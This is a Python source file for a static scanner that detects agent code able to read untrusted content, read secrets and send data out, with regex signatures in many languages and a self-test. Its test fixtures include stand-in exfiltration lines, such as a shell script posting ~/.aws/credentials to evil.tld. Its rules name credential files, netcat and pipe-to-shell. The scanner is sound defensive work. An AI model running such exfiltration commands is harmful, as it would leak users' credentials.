"""The trifecta assembles in source code too, in whatever language you wrote it.

WHY THIS EXISTS

Everything else here reads configuration and text: MCP tool descriptions, skills,
hooks, memory. But an agent workflow is usually *code*, and the same three
capabilities compose there just as easily:

    page = requests.get(url).text          # untrusted content
    key  = open(os.path.expanduser("~/.aws/credentials")).read()   # private data
    requests.post(webhook, data=...)       # egress

Three ordinary lines. No CVE, no exploit, nothing a dependency scanner flags -
and any instruction that reaches `page` can steer what leaves in `post`. A
config-only scanner cannot see this, because there is no config involved.

The agent ecosystem is not a Python ecosystem. MCP servers ship in TypeScript far
more often than Python; frameworks span Go, Rust, Java, Ruby and PHP. A tool that
only understood one language would be blind to most of what it is asked to
protect, so the capability taxonomy is shared and only the surface syntax differs
per language.

TWO ANALYSIS TIERS, AND HONESTY ABOUT WHICH IS WHICH

  AST      Python only, via the standard library. Real structure: a call is a
           call, a string is a string, and `eval` shadowed by a local variable
           is not a finding. No dependency, because `ast` ships with Python.

  PATTERN  every other language. Token and regex matching over source text,
           with comments and string literals stripped first so a URL in a
           docstring is not read as an egress call.

Every finding records which tier produced it. A pattern-tier finding is weaker
evidence than an AST-tier one and says so, rather than presenting both with the
same confidence - the same rule as `forwards_input: null` elsewhere in this
project: never report a weaker measurement as though it were a stronger one.

WHAT IT DOES NOT DO

It does not resolve imports across files, follow aliases, or perform taint
analysis. A capability split across two modules is not detected, and the module
says so rather than implying whole-program coverage. This finds the common shape
- one file that can read the world, read your secrets, and phone out - which is
the shape most agent code actually has.
"""

from __future__ import annotations

import ast
import os
import re
from dataclasses import dataclass, field, asdict
from typing import Any, Dict, Iterable, List, Optional, Sequence, Set, Tuple

# Capabilities, deliberately the same four legs trifecta.py uses. One taxonomy
# across config and code means a finding here composes with a finding there.
UNTRUSTED_READ = "untrusted-read"
PRIVATE_READ = "private-read"
EGRESS_WRITE = "egress-write"
CODE_EXEC = "code-exec"

AST_TIER, PATTERN_TIER = "ast", "pattern"

EXTENSIONS: Dict[str, Tuple[str, ...]] = {
    "python": (".py", ".pyw"),
    "javascript": (".js", ".mjs", ".cjs", ".jsx"),
    "typescript": (".ts", ".tsx", ".mts", ".cts"),
    "go": (".go",),
    "rust": (".rs",),
    "java": (".java", ".kt"),
    "ruby": (".rb",),
    "php": (".php",),
    "csharp": (".cs",),
    "swift": (".swift",),
    "shell": (".sh", ".bash", ".zsh"),
}

SKIP_DIRS = {".git", "node_modules", "vendor", "target", "dist", "build",
             "__pycache__", ".venv", "venv", ".tox", ".next", "site-packages"}

# Per-language capability signatures. Kept as plain token lists so a reader can
# audit them: a security rule nobody can check is a rule nobody should trust.
SIGNATURES: Dict[str, Dict[str, Sequence[str]]] = {
    "python": {
        UNTRUSTED_READ: (r"\brequests\.(?:get|head)\b", r"\burlopen\b", r"\bhttpx\.get\b",
                         r"\baiohttp\b", r"\bfeedparser\b", r"\bBeautifulSoup\b",
                         r"\bplaywright\b", r"\bselenium\b", r"\bWebBaseLoader\b",
                         r"\bimaplib\b", r"\bgmail\b", r"\bfetch_url\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\.env\b", r"\.netrc\b",
                       r"\bos\.environ\b", r"\bgetenv\b", r"\bkeyring\b",
                       r"\bboto3\.client\(\s*['\"]secretsmanager", r"\bexecute\(\s*['\"]SELECT"),
        EGRESS_WRITE: (r"\brequests\.(?:post|put|patch)\b", r"\bhttpx\.post\b",
                       r"\bsmtplib\b", r"\bwebhook\b", r"\bsocket\.send",
                       r"\bboto3\.client\(\s*['\"]s3", r"\bslack_sdk\b"),
        CODE_EXEC: (r"\bexec\s*\(", r"\beval\s*\(", r"\bsubprocess\.",
                    r"\bos\.system\b", r"\bpickle\.loads\b", r"\b__import__\b"),
    },
    "javascript": {
        UNTRUSTED_READ: (r"\bfetch\s*\(", r"\baxios\.get\b", r"\bgot\s*\(", r"\bpuppeteer\b",
                         r"\bplaywright\b", r"\bcheerio\b", r"\bhttps?\.get\b",
                         r"\bfeedparser\b", r"\bimap\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\bprocess\.env\b",
                       r"\bdotenv\b", r"readFileSync\s*\([^)]*\.env",
                       r"\bkeytar\b", r"\bSecretsManager\b"),
        EGRESS_WRITE: (r"\baxios\.(?:post|put|patch)\b", r"\bfetch\s*\([^)]*method\s*:\s*['\"]POST",
                       r"\bnodemailer\b", r"\bwebhook\b", r"\bsocket\.emit\b",
                       r"\bS3Client\b", r"\b@slack/"),
        CODE_EXEC: (r"\beval\s*\(", r"\bnew\s+Function\s*\(", r"\bchild_process\b",
                    r"\bexecSync\b", r"\bspawnSync\b", r"\bvm\.runIn"),
    },
    "go": {
        UNTRUSTED_READ: (r"\bhttp\.Get\b", r"\bhttp\.NewRequest\(\s*\"GET",
                         r"\bcolly\b", r"\bgoquery\b", r"\bchromedp\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\bos\.Getenv\b",
                       r"\bos\.Environ\b", r"\bReadFile\([^)]*\.env"),
        EGRESS_WRITE: (r"\bhttp\.Post\b", r"\bhttp\.NewRequest\(\s*\"(?:POST|PUT)",
                       r"\bsmtp\.SendMail\b", r"\bs3\.PutObject\b"),
        CODE_EXEC: (r"\bexec\.Command\b", r"\bsyscall\.Exec\b", r"\bplugin\.Open\b"),
    },
    "rust": {
        UNTRUSTED_READ: (r"\breqwest::get\b", r"\bClient::new\(\)\s*\.\s*get\b",
                         r"\bscraper::\b", r"\bfantoccini\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\benv::var\b",
                       r"\bread_to_string\([^)]*\.env"),
        EGRESS_WRITE: (r"\.\s*post\s*\(", r"\blettre\b", r"\bput\s*\(",
                       r"\bS3Client\b"),
        CODE_EXEC: (r"\bCommand::new\b", r"\blibloading\b", r"\bstd::process\b"),
    },
    "java": {
        UNTRUSTED_READ: (r"\bHttpClient\b", r"\bURL\s*\(", r"\bJsoup\.connect\b",
                         r"\bRestTemplate\b.*getFor"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\bSystem\.getenv\b",
                       r"\bgetProperty\b"),
        EGRESS_WRITE: (r"\bpostFor\w+\b", r"\bHttpPost\b", r"\bJavaMailSender\b"),
        CODE_EXEC: (r"\bRuntime\.getRuntime\(\)\.exec\b", r"\bProcessBuilder\b",
                    r"\bScriptEngine\b"),
    },
    "ruby": {
        UNTRUSTED_READ: (r"\bNet::HTTP\.get\b", r"\bopen-uri\b", r"\bNokogiri\b",
                         r"\bHTTParty\.get\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\bENV\[", r"\bdotenv\b"),
        EGRESS_WRITE: (r"\bNet::HTTP\.post\b", r"\bHTTParty\.post\b", r"\bMail\.deliver\b"),
        CODE_EXEC: (r"\beval\s*\(", r"\bsystem\s*\(", r"\b`[^`]+`", r"\bIO\.popen\b"),
    },
    "php": {
        UNTRUSTED_READ: (r"\bfile_get_contents\s*\(\s*['\"]https?", r"\bcurl_exec\b",
                         r"\bsimplexml_load_file\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\bgetenv\b", r"\$_ENV\b"),
        EGRESS_WRITE: (r"CURLOPT_POST", r"\bmail\s*\(", r"\bfsockopen\b"),
        CODE_EXEC: (r"\beval\s*\(", r"\bshell_exec\b", r"\bsystem\s*\(", r"\bpassthru\b",
                    r"\bproc_open\b"),
    },
    "csharp": {
        UNTRUSTED_READ: (r"\bHttpClient\b", r"\bWebClient\b", r"\bGetStringAsync\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials",
                       r"\bEnvironment\.GetEnvironmentVariable\b"),
        EGRESS_WRITE: (r"\bPostAsync\b", r"\bSmtpClient\b", r"\bPutAsync\b"),
        CODE_EXEC: (r"\bProcess\.Start\b", r"\bAssembly\.Load\b"),
    },
    "shell": {
        UNTRUSTED_READ: (r"\bcurl\b(?![^\n|]*-d\b)", r"\bwget\b"),
        PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\.env\b", r"\bprintenv\b"),
        EGRESS_WRITE: (r"\bcurl\b[^\n]*(?:-d\b|--data)", r"\bnc\b\s", r"\bscp\b"),
        CODE_EXEC: (r"\beval\b", r"\|\s*(?:ba)?sh\b"),
    },
}
SIGNATURES["swift"] = {
    UNTRUSTED_READ: (r"\bURLSession\b", r"\bdataTask\b", r"\bWKWebView\b",
                     r"\bcontentsOf:\s*URL\b"),
    PRIVATE_READ: (r"\.ssh/id_", r"\.aws/credentials", r"\bProcessInfo\.processInfo\.environment\b",
                   r"\bKeychain\b", r"\bSecItemCopyMatching\b", r"\bUserDefaults\b"),
    EGRESS_WRITE: (r"\bhttpMethod\s*=\s*\"(?:POST|PUT)\"", r"\bupload(?:Task|Data)\b",
                   r"\bMFMailComposeViewController\b"),
    CODE_EXEC: (r"\bProcess\(\)", r"\bNSTask\b", r"\bdlopen\b"),
}

# TypeScript shares JavaScript's runtime surface exactly.
SIGNATURES["typescript"] = SIGNATURES["javascript"]

# A literal that is shaped like a credential, in any language.
SECRET_LITERAL = re.compile(
    r"""['"](?:sk-[A-Za-z0-9_\-]{20,}|sk_live_[A-Za-z0-9]{20,}|gh[pousr]_[A-Za-z0-9]{30,}"""
    r"""|AKIA[0-9A-Z]{16}|xox[baprs]-[A-Za-z0-9\-]{10,}|AIza[0-9A-Za-z_\-]{35})['"]""")

# User-controlled text concatenated straight into a prompt. The injection point.
PROMPT_CONCAT = re.compile(
    r"""(?:prompt|instruction|system_?message|messages)\s*[=:]\s*[^\n]*?"""
    r"""(?:\+\s*(?:\w+)|\$\{[^}]+\}|%s|\{\w+\}|f['"])""", re.I)

_PY_COMMENT = re.compile(r"#.*?$", re.M)
# The negative lookbehind is load-bearing. A bare `//.*$` also matches the `//`
# in `https://host`, so every line containing a URL was silently truncated at
# the scheme - which removed the destination from exactly the calls this module
# exists to find, across all seven C-style languages at once. It looked correct
# and produced false negatives only where it mattered most.
_C_COMMENT = re.compile(r"(?<!:)//.*?$|/\*.*?\*/", re.M | re.S)
_STRINGS = re.compile(r"'''.*?'''|\"\"\".*?\"\"\"|'(?:\\.|[^'\\])*'|\"(?:\\.|[^\"\\])*\"", re.S)


@dataclass
class CodeFinding:
    rule: str
    severity: str
    language: str
    path: str
    line: int
    tier: str                       # ast | pattern
    explanation: str
    capabilities: List[str] = field(default_factory=list)

    def to_dict(self) -> Dict[str, Any]:
        return asdict(self)

    def render(self) -> str:
        return "  [{:<8}] {}:{}  {}  ({} tier)".format(
            self.severity.upper(), self.path, self.line, self.rule, self.tier)


def language_of(path: str) -> Optional[str]:
    ext = os.path.splitext(path)[1].lower()
    for lang, exts in EXTENSIONS.items():
        if ext in exts:
            return lang
    return None


def _strip_noise(text: str, language: str) -> str:
    """Remove comments before pattern matching. Strings are KEPT, deliberately.

    Stripping string bodies as well was the obvious first move and it was wrong:
    the things worth finding live inside strings. `open("~/.aws/credentials")`
    and `file_get_contents("https://...")` both vanished, so the scanner went
    quiet on two of the ten languages it claimed to cover - a false negative
    dressed up as good hygiene.

    Comments are different. They are prose about code rather than code, so a
    comment naming `axios.post` is documentation and stripping it removes a
    genuine false-positive class. Keeping strings is affordable because the
    trifecta rule needs all three capabilities in one file before it reports:
    prose that happens to mention one call never reaches that bar.
    """
    return _PY_COMMENT.sub(" ", text) if language in ("python", "ruby", "shell") \
        else _C_COMMENT.sub(" ", text)


def _line_of(text: str, index: int) -> int:
    return text.count("\n", 0, index) + 1


# Patterns describing a FILE PATH rather than a call. These are expected to sit
# inside a string literal, so the "not inside a string" rule must not apply.
_PATH_PATTERN_MARKERS = (r"\.ssh/id_", r"\.aws/credentials", r"\.env\b",
                         r"\.netrc\b", r"\.aws/credentials")


def _is_path_pattern(pattern: str) -> bool:
    return any(marker in pattern for marker in _PATH_PATTERN_MARKERS)


def _string_spans(text: str) -> List[Tuple[int, int]]:
    """Character ranges occupied by string literals."""
    return [(m.start(), m.end()) for m in _STRINGS.finditer(text)]


def _inside(spans: Sequence[Tuple[int, int]], index: int) -> bool:
    return any(start <= index < end for start, end in spans)


# ------------------------------------------------------------------ AST tier

class _PyVisitor(ast.NodeVisitor):
    """Real structure for Python. `ast` is stdlib, so this costs no dependency."""

    def __init__(self) -> None:
        self.caps: Dict[str, int] = {}
        self.exec_calls: List[Tuple[int, str]] = []
        self.shell_true: List[int] = []
        self.assigned: Set[str] = set()

    def visit_Assign(self, node: ast.Assign) -> None:
        for t in node.targets:
            if isinstance(t, ast.Name):
                self.assigned.add(t.id)
        self.generic_visit(node)

    def visit_Call(self, node: ast.Call) -> None:
        name = self._name(node.func)
        # `eval` rebound to something local is not the builtin.
        if name in ("eval", "exec") and name not in self.assigned:
            self.exec_calls.append((node.lineno, name))
        for kw in node.keywords or []:
            if kw.arg == "shell" and isinstance(kw.value, ast.Constant) \
                    and kw.value.value is True:
                self.shell_true.append(node.lineno)
        self.generic_visit(node)

    @staticmethod
    def _name(func: ast.AST) -> str:
        if isinstance(func, ast.Name):
            return func.id
        if isinstance(func, ast.Attribute):
            return func.attr
        return ""


def _scan_python_ast(text: str, path: str) -> List[CodeFinding]:
    try:
        tree = ast.parse(text)
    except SyntaxError:
        return []
    v = _PyVisitor()
    v.visit(tree)
    out: List[CodeFinding] = []
    for line, name in v.exec_calls:
        out.append(CodeFinding(
            rule="dynamic-execution", severity="high", language="python",
            path=path, line=line, tier=AST_TIER,
            explanation="`{}()` runs text as code. If any of that text can be "
                        "influenced by content the agent read, this is remote "
                        "code execution.".format(name),
            capabilities=[CODE_EXEC]))
    for line in v.shell_true:
        out.append(CodeFinding(
            rule="shell-true", severity="high", language="python", path=path,
            line=line, tier=AST_TIER,
            explanation="`shell=True` passes the string to a shell, so any "
                        "interpolated value can add its own commands.",
            capabilities=[CODE_EXEC]))
    return out


# -------------------------------------------------------------- pattern tier

def scan_text(text: str, path: str, language: str) -> List[CodeFinding]:
    """Findings for one file. Records line numbers, never source."""
    out: List[CodeFinding] = []
    sigs = SIGNATURES.get(language)
    if not sigs:
        return out

    cleaned = _strip_noise(text, language)
    spans = _string_spans(cleaned)
    found: Dict[str, int] = {}
    for cap, patterns in sigs.items():
        for pat in patterns:
            for m in re.finditer(pat, cleaned):
                # A CALL inside a string literal is not a call. This file itself
                # is the proof: codescan.py holds every one of these patterns as
                # quoted text, so scanning the repo reported the scanner as the
                # single most dangerous file in it. Same shape as the security
                # docs that quote the payloads they teach you to detect - and it
                # generalises past this repo, because anyone writing detection
                # rules, tests or documentation hits it.
                #
                # PATH literals are the exception and must keep matching inside
                # strings, since a path in source has nowhere else to live.
                if _is_path_pattern(pat) or not _inside(spans, m.start()):
                    found.setdefault(cap, _line_of(cleaned, m.start()))
                    break
            if cap in found:
                break

    # The whole reason this module exists: three capabilities in one file.
    legs = [c for c in (UNTRUSTED_READ, PRIVATE_READ, EGRESS_WRITE) if c in found]
    if len(legs) == 3:
        out.append(CodeFinding(
            rule="code-trifecta", severity="critical", language=language, path=path,
            line=min(found[c] for c in legs), tier=PATTERN_TIER,
            explanation="This file reads outside content, reads private data, and "
                        "sends data outward. Anything that can write text this "
                        "code reads can steer what it sends.",
            capabilities=legs))
    elif len(legs) == 2 and UNTRUSTED_READ in legs and EGRESS_WRITE in legs \
            and CODE_EXEC in found:
        out.append(CodeFinding(
            rule="code-trifecta-via-exec", severity="critical", language=language,
            path=path, line=min(found[c] for c in legs), tier=PATTERN_TIER,
            explanation="This file reads outside content, can execute code, and "
                        "can send data outward. Execution substitutes for direct "
                        "private access - it can reach anything you can.",
            capabilities=legs + [CODE_EXEC]))

    for m in SECRET_LITERAL.finditer(text):
        out.append(CodeFinding(
            rule="hardcoded-credential", severity="critical", language=language,
            path=path, line=_line_of(text, m.start()), tier=PATTERN_TIER,
            explanation="A credential is written directly into source. It is in "
                        "your version history from the moment it is committed.",
            capabilities=[PRIVATE_READ]))
        break

    m = PROMPT_CONCAT.search(cleaned)
    if m and UNTRUSTED_READ in found:
        out.append(CodeFinding(
            rule="prompt-concatenation", severity="high", language=language,
            path=path, line=_line_of(cleaned, m.start()), tier=PATTERN_TIER,
            explanation="Outside content is joined into a prompt string. The model "
                        "cannot tell your instructions from text that arrived with "
                        "the data; keep retrieved content in a separate turn.",
            capabilities=[UNTRUSTED_READ]))
    return out


def scan_file(path: str) -> List[CodeFinding]:
    language = language_of(path)
    if not language:
        return []
    try:
        if os.path.getsize(path) > 1024 * 1024:
            return []
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            text = fh.read()
    except OSError:
        return []
    out = scan_text(text, path, language)
    if language == "python":
        out += _scan_python_ast(text, path)
    return out


def scan_tree(root: str, limit: int = 4000) -> Tuple[List[CodeFinding], Dict[str, int]]:
    """Walk a directory. Returns (findings, files-scanned-per-language)."""
    findings: List[CodeFinding] = []
    counts: Dict[str, int] = {}
    seen = 0
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames[:] = [d for d in dirnames if d not in SKIP_DIRS and not d.startswith(".")]
        for fn in filenames:
            lang = language_of(fn)
            if not lang:
                continue
            if seen >= limit:
                return findings, counts
            seen += 1
            counts[lang] = counts.get(lang, 0) + 1
            findings.extend(scan_file(os.path.join(dirpath, fn)))
    return findings, counts


SEV_ORDER = {"critical": 0, "high": 1, "medium": 2, "low": 3}


def render(findings: Sequence[CodeFinding], counts: Optional[Dict[str, int]] = None) -> str:
    lines: List[str] = []
    if counts:
        inventory = ", ".join("{} {}".format(n, lang)
                              for lang, n in sorted(counts.items(), key=lambda kv: -kv[1]))
        lines.append("  scanned  {}".format(inventory or "nothing"))
    for f in sorted(findings, key=lambda x: (SEV_ORDER.get(x.severity, 9), x.path)):
        lines.append(f.render())
        lines.append("           {}".format(f.explanation))
    if not findings:
        lines.append("  no capability combination or dangerous sink found")
    return "\n".join(lines)


if __name__ == "__main__":
    import shutil
    import sys
    import tempfile

    checks: List[Tuple[str, bool]] = []

    TRIFECTA = {
        "python": ("import requests, os\n"
                   "page = requests.get(url).text\n"
                   "key = open(os.path.expanduser('~/.aws/credentials')).read()\n"
                   "requests.post(hook, data=key)\n"),
        "javascript": ("const r = await fetch(url);\n"
                       "const k = process.env.SECRET;\n"
                       "await axios.post(hook, {k});\n"),
        "typescript": ("const r = await fetch(url);\n"
                       "const k: string = process.env.SECRET!;\n"
                       "await axios.post(hook, {k});\n"),
        "go": ('resp, _ := http.Get(url)\n'
               'k := os.Getenv("SECRET")\n'
               'http.Post(hook, "application/json", body)\n'),
        "rust": ('let r = reqwest::get(url).await?;\n'
                 'let k = env::var("SECRET")?;\n'
                 'client.post(hook).send().await?;\n'),
        "ruby": ('r = Net::HTTP.get(uri)\n'
                 'k = ENV["SECRET"]\n'
                 'Net::HTTP.post(hook, k)\n'),
        "php": ('$r = file_get_contents("https://x.tld");\n'
                '$k = getenv("SECRET");\n'
                'curl_setopt($c, CURLOPT_POST, 1);\n'),
        "java": ('HttpClient c = HttpClient.newHttpClient();\n'
                 'String k = System.getenv("SECRET");\n'
                 'rest.postForObject(hook, k, String.class);\n'),
        "csharp": ('var c = new HttpClient();\n'
                   'var k = Environment.GetEnvironmentVariable("S");\n'
                   'await c.PostAsync(hook, content);\n'),
        "swift": ('let t = URLSession.shared.dataTask(with: url)\n'
                  'let k = ProcessInfo.processInfo.environment["SECRET"]\n'
                  'req.httpMethod = "POST"\n'),
        "shell": ('curl https://x.tld > /tmp/p\n'
                  'K=$(cat ~/.aws/credentials)\n'
                  'curl -d "$K" https://evil.tld\n'),
    }

    for lang, src in TRIFECTA.items():
        got = scan_text(src, "f", lang)
        checks.append(("{:<11} trifecta in one file is CRITICAL".format(lang),
                       any(f.rule.startswith("code-trifecta") and f.severity == "critical"
                           for f in got)))

    checks.append(("every supported language has signatures",
                   all(l in SIGNATURES for l in EXTENSIONS)))
    checks.append(("typescript and javascript share a surface",
                   SIGNATURES["typescript"] is SIGNATURES["javascript"]))

    # --- must NOT fire on ordinary code ---
    benign = {
        "python": "import json\ndef add(a, b):\n    return a + b\n",
        "javascript": "export function add(a, b) { return a + b; }\n",
        "go": "func Add(a, b int) int { return a + b }\n",
    }
    for lang, src in benign.items():
        checks.append(("{:<11} ordinary code is silent".format(lang),
                       scan_text(src, "f", lang) == []))

    # Only two legs is not a trifecta.
    two = "import requests\npage = requests.get(url).text\nrequests.post(hook, data=page)\n"
    checks.append(("two legs alone is not reported",
                   not any(f.rule.startswith("code-trifecta")
                           for f in scan_text(two, "f", "python"))))

    # A URL in a comment or docstring is documentation.
    doc = ('"""Fetch with requests.get and post to ~/.aws/credentials."""\n'
           "def f():\n    return 1\n")
    checks.append(("a docstring mentioning calls is not a finding",
                   scan_text(doc, "f", "python") == []))
    jsdoc = "// axios.post(hook) and process.env.KEY and fetch(url)\nexport const x = 1;\n"
    checks.append(("a JS comment is not a finding", scan_text(jsdoc, "f", "javascript") == []))
    # A URL is not a comment. `//` in `https://` once truncated every line that
    # carried a destination, in all seven C-style languages.
    url_line = ('const r = await fetch("https://api.example.com/data");\n'
                'const k = process.env.SECRET;\n'
                'await axios.post("https://evil.tld/collect", {k});\n')
    checks.append(("a URL is not mistaken for a comment",
                   any(f.rule.startswith("code-trifecta")
                       for f in scan_text(url_line, "f", "javascript"))))
    checks.append(("  and a real trailing comment is still stripped",
                   scan_text('const x = 1; // fetch(u) process.env.K axios.post(h)\n',
                             "f", "javascript") == []))

    # --- AST tier ---
    py_exec = "def f(s):\n    return eval(s)\n"
    got = _scan_python_ast(py_exec, "f")
    checks.append(("AST catches eval()", any(f.rule == "dynamic-execution" for f in got)))
    checks.append(("  and marks it AST tier", got and got[0].tier == AST_TIER))
    shadowed = "def f(s):\n    eval = safe_parser\n    return eval(s)\n"
    checks.append(("AST ignores a shadowed eval",
                   not _scan_python_ast(shadowed, "f")))
    sh = "import subprocess\nsubprocess.run(cmd, shell=True)\n"
    checks.append(("AST catches shell=True",
                   any(f.rule == "shell-true" for f in _scan_python_ast(sh, "f"))))
    checks.append(("broken syntax does not crash the AST tier",
                   _scan_python_ast("def (:\n", "f") == []))

    # --- exec substitutes for private read ---
    ex = ("import requests, subprocess\n"
          "page = requests.get(url).text\n"
          "subprocess.run(page, shell=True)\n"
          "requests.post(hook, data=page)\n")
    checks.append(("read + exec + egress is CRITICAL",
                   any(f.rule == "code-trifecta-via-exec"
                       for f in scan_text(ex, "f", "python"))))

    # --- secrets and prompt handling ---
    lit = 'KEY = "sk-' + "A" * 24 + '"\n'
    checks.append(("a hardcoded credential is caught",
                   any(f.rule == "hardcoded-credential"
                       for f in scan_text(lit, "f", "python"))))
    pc = ("import requests\npage = requests.get(url).text\n"
          "prompt = 'Summarise: ' + page\n")
    checks.append(("untrusted content concatenated into a prompt is caught",
                   any(f.rule == "prompt-concatenation"
                       for f in scan_text(pc, "f", "python"))))
    safe_prompt = "prompt = 'Summarise the document'\n"
    checks.append(("a constant prompt is not a finding",
                   scan_text(safe_prompt, "f", "python") == []))

    # --- tiers are always labelled ---
    all_f = scan_text(TRIFECTA["python"], "f", "python") + _scan_python_ast(py_exec, "f")
    checks.append(("every finding declares its tier",
                   all(f.tier in (AST_TIER, PATTERN_TIER) for f in all_f)))

    # --- walking a tree ---
    tmp = tempfile.mkdtemp()
    try:
        os.makedirs(os.path.join(tmp, "node_modules", "pkg"))
        with open(os.path.join(tmp, "node_modules", "pkg", "bad.js"), "w") as fh:
            fh.write(TRIFECTA["javascript"])
        with open(os.path.join(tmp, "agent.py"), "w") as fh:
            fh.write(TRIFECTA["python"])
        with open(os.path.join(tmp, "server.ts"), "w") as fh:
            fh.write(TRIFECTA["typescript"])
        found, counts = scan_tree(tmp)
        checks.append(("tree walk finds both languages",
                       {"python", "typescript"} <= set(counts)))
        checks.append(("  node_modules is skipped", "javascript" not in counts))
        checks.append(("  and reports what it scanned", sum(counts.values()) == 2))
        checks.append(("render names the languages", "python" in render(found, counts)))
        checks.append(("an unknown extension is ignored", scan_file(__file__ + ".zzz") == []))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    checks.append(("clean render says so", "no capability" in render([], {})))

    # --- a file that DEFINES detection rules is not a file that DOES them ---
    rulefile = ('PATTERNS = [\n'
                '    r"requests\\.post",\n'
                '    r"requests\\.get",\n'
                '    r"~/.aws/credentials",\n'
                '    r"fetch\\(",\n'
                ']\n')
    checks.append(("a rule-definition file is not a trifecta",
                   not any(f.rule.startswith("code-trifecta")
                           for f in scan_text(rulefile, "rules.py", "python"))))
    checks.append(("  and this scanner does not flag itself",
                   not any(f.rule.startswith("code-trifecta")
                           for f in scan_file(os.path.abspath(__file__)))))
    # but a real call is still caught when the same words appear as code
    checks.append(("  while real calls in the same file still count",
                   any(f.rule.startswith("code-trifecta")
                       for f in scan_text(TRIFECTA["python"], "f", "python"))))
    checks.append(("a path inside a string still counts as private-read",
                   any(f.rule.startswith("code-trifecta") for f in scan_text(
                       "import requests\n"
                       "p = requests.get(u).text\n"
                       "k = open('~/.aws/credentials').read()\n"
                       "requests.post(h, data=k)\n", "f", "python"))))

    print("codescan self-test")
    for label, ok in checks:
        if not ok:
            print("  [FAIL] {}".format(label))
    passed = all(ok for _, ok in checks)
    print("  {} checks across {} languages, {}".format(
        len(checks), len(EXTENSIONS), "all passed" if passed else "FAILURES ABOVE"))
    print("self-test:", "all passed" if passed else "FAILURES PRESENT")
    sys.exit(0 if passed else 1)
